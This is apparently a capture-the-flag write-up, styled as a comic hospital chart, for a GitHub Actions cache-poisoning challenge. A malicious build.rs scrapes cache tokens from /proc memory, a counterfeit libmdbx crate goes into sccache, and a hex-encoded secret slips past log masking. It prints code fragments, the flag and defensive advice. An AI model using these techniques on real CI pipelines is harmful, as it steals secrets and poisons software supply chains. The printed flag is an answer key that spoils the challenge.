# 🏥 St. Cargo's General Hospital — Emergency Admission Chart

<p align="center">
  <img alt="Triage" src="https://img.shields.io/badge/triage-RED-b00020">
  <img alt="Department" src="https://img.shields.io/badge/dept-Gastroenterology%20%2F%20Supply%20Chain-005f73">
  <img alt="Onset" src="https://img.shields.io/badge/onset-post--PR-2b6cb0">
  <img alt="Prognosis" src="https://img.shields.io/badge/prognosis-1%20flag-8a2be2">
</p>

**Category:** Misc | **Difficulty:** "It's probably nothing" → ICU | **Patient:** `restaurant_cli` (Rust, full term) | **Flag:** `GPNCTF{I_H0pE_YOu_Did_NOT_hI7_thi5_l0ADB34RInG_3NVIRonm3Nt_v4r1Ab1E}`

> ⭐⭐⭐⭐⭐ "Ate here once. Was hospitalized. The ambiance was lovely though, would contract botulism again." — *Yelp review, since removed by counsel*

---

## CHIEF COMPLAINT

Patient `restaurant_cli` presented to the ER at 03:14 with acute, projectile **secret leakage** following ingestion of a dependency it believed to be `libmdbx`. Family insists the meal "looked completely normal" and "was from a trusted supplier." It was not. It never is. It's always the trusted supplier.

The triage nurse (me) took one look at the patient's GitHub Actions logs, sighed the sigh of a person who has seen this exact case forty times, and wrote **"foodborne — supply chain"** on the chart before the patient had even finished describing its symptoms.

This is that chart. I'm legally required to write it. You are not legally required to read it, but you scrolled past three ads to get here, so let's not pretend either of us has anywhere better to be.

---

## HISTORY OF PRESENT ILLNESS

Let me paint you the scene, the way every food blog paints you a scene before telling you how much flour to use.

The patient runs a charming little farm-to-table restaurant database. A real two-table operation — adorable. Its whole life is one Rust binary that stores restaurant entries in an MDBX database. Wholesome. The kind of program you'd let babysit your kids.

The restaurant had two staff entrances, and **this is where the poisoning gets in**, so pay attention even though you came here for the jokes:

- **The loading dock (`test.yaml`)** — a `pull_request_target` workflow. Any rando off the street (an untrusted PR) could walk up to this door and the restaurant would *cook their food for them* inside the real kitchen. The door had a sign on it. The sign said, and I am quoting the actual source verbatim:

  ```yaml
  # SAFETY: ... It does not have access to any secrets and only runs a limited
  # set of commands that are safe to execute in this context.
  # Contrary to popular belief, this is completely safe.
  ```

  Reader. *Reader.* When the health code itself says "contrary to popular belief, this is completely safe," that is the food-service equivalent of a man saying "I'm not racist, but—." Popular belief was correct. Popular belief is always correct. I have a whole drawer of charts proving popular belief correct.

- **The head chef's office (`release.yml`)** — the privileged workflow. *This* one had the secret recipe. Literally. It runs the patient with the flag handed in as an argument:

  ```bash
  ./target/release/restaurant_cli add "The best food place" "${{ secrets.FLAG }}"
  ```

  The flag goes in the soup. We just have to be in the room when the soup is served.

The two doors did not talk to each other. The loading-dock crew never saw the secret recipe. So on paper, contaminating the loading dock should never reach the head chef's soup.

On paper. We don't practice medicine on paper. We practice it in the **shared walk-in fridge.**

---

## THE WALK-IN FRIDGE (Pathophysiology, or: How the Bug Travels)

Both kitchens shared one compiler-cache fridge: **`sccache`**, backed by the GitHub Actions cache.

If you've never met `sccache`, it's `ccache` for Rust — a fridge full of pre-cooked dependency leftovers. Instead of slaving over a hot `rustc` to recompile `libmdbx` from scratch every single time, the build computes a little label (a cache key), checks the fridge, and if there's a container with that label already in there, it just **reheats the leftovers** and serves them. Faster! Efficient! What could go wrong!

Here is what could go wrong, and it is the entire disease:

> **The loading-dock crew and the head chef share one fridge. If a stranger at the loading dock can sneak a poisoned Tupperware into that fridge — with the right label — the head chef will later reheat it and serve it in the secret-recipe soup.**

That's the food poisoning. Not a knife to the binary. Not a stack overflow. Just a stranger relabeling a leftovers container in a fridge nobody locked. Dark, quiet, and so much more embarrassing than getting stabbed.

---

## ADMISSION LABS (How We Got Code Execution at the Loading Dock)

The `pull_request_target` workflow doesn't just *look* at the stranger's PR — it `checkout`s the merged code and runs `cargo test` on it. And here's the medical curiosity that this whole challenge hinges on:

**In Rust, `cargo test` runs `build.rs` first. `build.rs` is arbitrary code.**

So I opened a PR that added a `build.rs`. That's it. That's the needle. The moment the loading-dock workflow ran `cargo test`, my `build.rs` was executing inside the real GitHub Actions runner — uninvited, in the kitchen, wearing a stolen apron.

```rust
// build.rs — looks like a build script, is actually a houseguest who reads your mail
fn main() {
    let script = r###"import os, re, ... # ~200 lines of Python that should not be there
    "###;
    // ... spawn python, go rummaging ...
}
```

Important symptom: the loading-dock crew **never had the flag secret.** `cat $FLAG` returns nothing but the cold indifference of the void. We have code execution, but we're in the wrong room. We have to poison the fridge and *wait for the chef.*

---

## THE PATHOGEN, CULTURED (Talking to the Cache Service)

To put a Tupperware in the fridge I needed the fridge's keycard: the GitHub Actions cache service token. It wasn't politely sitting in `$ACTIONS_RUNTIME_TOKEN` for me. But the runner process had it in memory, and a houseguest with `build.rs` privileges can read the house's mail. So the script:

1. Scanned every `/proc/*/environ` for `ACTIONS_RUNTIME_TOKEN=`,
2. Then scanned readable `/proc/*/mem` for anything **JWT-shaped** (`eyJ...eyJ...`) — even handling the UTF-16LE strings the .NET runner likes to keep,
3. And **validated each candidate** by actually poking the cache API with it.

```python
jwt_re = re.compile(rb'eyJ[A-Za-z0-9_-]{10,2000}\.eyJ[A-Za-z0-9_-]{10,5000}\.[A-Za-z0-9_-]{10,2000}')
```

The working counter was the v2 cache service, which — and this is the kind of detail that turns a 20-minute job into an evening — does **not** speak JSON. It speaks **protobuf**, hand-rolled by us with little `varint`/`lstr` helpers because of course it does:

```text
https://results-receiver.actions.githubusercontent.com/twirp/github.actions.results.api.v1.CacheService/
  ├─ CreateCacheEntry
  ├─ FinalizeCacheEntryUpload
  └─ GetCacheEntryDownloadURL
```

The fridge's barcode system, by the way, is a 64-char hex `VERSION` that's just `SHA256("sccache-v0.14.0")`. Our poisoned container had to wear that exact barcode or the chef wouldn't reach for it.

---

## THE CONTAMINATED DISH (Cooking the Fake `libmdbx`)

The patient imports a handful of things from `libmdbx`:

```rust
use libmdbx::{Database, DatabaseOptions, NoWriteMap, TableFlags, WriteFlags};
```

So my counterfeit `libmdbx` only had to implement *enough* of that menu to compile and run. The one dish that matters is `put`, because the head chef's smoke test does this:

```rust
txn.put(&table, name.as_bytes(), info.as_bytes(), WriteFlags::UPSERT)?;
```

`info` **is the flag.** So my counterfeit `put` simply plates it as hex on the way out:

```rust
pub fn put(&self, _t: &Table, _k: &[u8], val: &[u8], _f: WriteFlags) -> Result<(), Box<dyn Error>> {
    print!("FOOD_FLAG_HEX=");
    for b in val { print!("{:02x}", b); }
    println!();
    Ok(())
}
```

> [!TIP]
> **Why hex?** GitHub's log masking is the kitchen's allergy-warning sticker — it slaps a `***` over the *exact* secret string everywhere it appears. But it doesn't recognize the secret wearing a hex disguise. We're not sneaking the flag past the bouncer; we're sneaking it past in a fake mustache. The bouncer waves the mustache right through.

I then compiled the counterfeit crate with the **exact same crate name and metadata suffix** as the real cached artifact (`-040c1e81da8e6572`), so the filenames inside the container matched byte-for-byte:

```bash
rustc --crate-name libmdbx fake/lib.rs --edition=2024 --crate-type lib \
  --emit=dep-info,metadata,link -C opt-level=3 \
  -C metadata=040c1e81da8e6572 -C extra-filename=-040c1e81da8e6572 --out-dir out
```

Then packed it into a `sccache`-shaped zip: entries stored uncompressed at the zip layer, each *file's contents* zstd-compressed (that's just how `sccache` wraps its leftovers), with a matching `stderr` entry full of Rust artifact JSON so it looked like a real cook had made it. Tupperware sealed. Barcode printed. Looks exactly like grandma's `libmdbx`. Tastes like a subpoena.

---

## COMPLICATIONS (The Part Where the Patient's Condition Worsened)

Here's the dead end that cost me real time, plated for your education.

**GitHub Actions cache keys are immutable.** You cannot just overwrite the chef's good leftovers with your poisoned ones. `CreateCacheEntry` on an existing key returns the medical equivalent of a closed door:

```json
{ "code": "already_exists" }
```

So the *real* `libmdbx` container had to **disappear from the fridge first.** The fridge has a size limit and evicts old stuff to make room — so I had the loading-dock crew shovel in **giant filler containers** until the real `libmdbx` got bumped out the back.

The elegant bit: the filler containers were **sparse Azure page blobs** — Tupperware that *claims* to be gigabytes but is mostly empty air. We tell the fridge "this leftovers box is enormous" without actually hauling gigabytes up the stairs. Evict the original, slide our poisoned box into the now-vacant key. The fridge never noticed the swap. Fridges never do. That's the whole tragedy of fridges.

---

## DISCHARGE EVENT (Triggering the Chef)

With the poisoned container sitting in the fridge under the right barcode, I rang the bell for the head chef by commenting on the PR:

```text
/release
```

The release workflow dutifully built the **real `main` branch** — none of my malicious source, clean as a whistle, the chef would pass any audit. But `cargo build` got to `libmdbx`, checked the fridge, found a container with the perfect barcode, and **reheated my poison instead of cooking the real thing.** Then it ran the smoke test, my fake `put` fired, and:

```text
FOOD_FLAG_HEX=47504e4354467b495f483070455f594f755f4469645f4e4f545f6849375f74686
                  9355f6c30414442333452496e475f334e5649526f6e6d334e745f7634723141623145
                  7d
```

Run that hex through a decoder — the only stomach pump on call tonight:

```text
GPNCTF{I_H0pE_YOu_Did_NOT_hI7_thi5_l0ADB34RInG_3NVIRonm3Nt_v4r1Ab1E}
```

Patient leaked the secret recipe in the recovery ward. No single line of code ever said "print the flag." The chef simply served a dish someone else had poisoned, and the poison's only job was to talk.

---

## ⭐ PATIENT REVIEWS (Discharge Survey)

> ⭐⭐⭐⭐⭐ **GitGudGertrude** — *"The `pull_request_target` special is to DIE for. And I nearly did! The hex garnish is essential, do NOT let them mask your flag."*

> ⭐⭐☆☆☆ **anon** — *"Cache keys are immutable so I couldn't overwrite. Had to evict with sparse blobs first — wish the recipe said that up top instead of 600 words in."* → **Nurse:** *We don't do that here.*

> ⭐⭐⭐⭐⭐ **CISO_Karen** — *"Showed this to my engineers. Two of them resigned. Five stars."*

---

## ATTENDING'S NOTES (Key Takeaways)

- **`pull_request_target` is a loading dock with no lock.** It runs untrusted PR code *with the trust of the target repo.* The comment swearing it's safe is part of the disease, not a cure.
- **`build.rs` is code execution wearing a build-tool costume.** Run `cargo test` on a stranger's branch and you've invited them into your kitchen.
- **Shared caches are shared needles.** The loading dock and the head chef never spoke — but they shared one `sccache` fridge, and that was enough to carry the contagion across the air gap.
- **Compiler artifacts are food.** A cached `.rlib` is something a *later, more privileged* build will trust and execute. Poisoning the cache is poisoning the supply chain.
- **Log masking hides the string, not the encoding.** Hex is a fake mustache. The `***` bouncer can't see through it.
- **Immutability is a speed bump, not a wall.** Can't overwrite the key? Evict it (cheaply, with sparse blobs) and recreate it. The fridge forgets.

### The cure (for the defending chefs)

Test forks with plain `pull_request` (no secrets, no privilege). Never `checkout` *and execute* PR code under `pull_request_target`. Give release and PR workflows **separate cache namespaces** so the fridges never touch. Don't let untrusted writers populate a cache a privileged build reads. And — chef's pet peeve — stop passing secrets as command-line arguments where every child process can taste them.

---

## 🩺 ATTENDING'S CONFESSION (Who Actually Wrote This Chart)

In the interest of not committing chart fraud, which is a real crime they take your license for: **I diagnosed and treated the patient; an LLM helped me write up the chart.**

The exploit is mine — the `pull_request_target` → `build.rs` code execution, scraping the cache token out of `/proc`, hand-rolling protobuf at the v2 cache service, baking the counterfeit `libmdbx` with the matching metadata suffix, the sparse-blob eviction dance to beat immutable keys, the hex trick to dodge log masking, and the `/release` trigger that made the chef serve my poison. That's the medicine.

What I brought the LLM in for is **bedside manner** — turning my pile of protobuf bytes and `cargo:warning=` debug spew into something a human can read without an attending present, and holding the hospital-chart bit together so the dark jokes land while the technical chain stays clinically accurate. I'm the one who poisoned the fridge; the model is the one who wrote it up legibly enough that you'll actually remember not to do this to your own repo.

If the chart reads well, it's because the diagnosis and the dictation both showed up. If you came purely for the symptoms with no theatrics, the raw pathology is right here:

```text
GPNCTF{I_H0pE_YOu_Did_NOT_hI7_thi5_l0ADB34RInG_3NVIRonm3Nt_v4r1Ab1E}
```

Wash your hands. Lock your fridge. And for the love of god, stop writing "completely safe" in your workflow comments — the chart writes itself after that.

*— Discharged. Follow up with your platform security team in two weeks.*
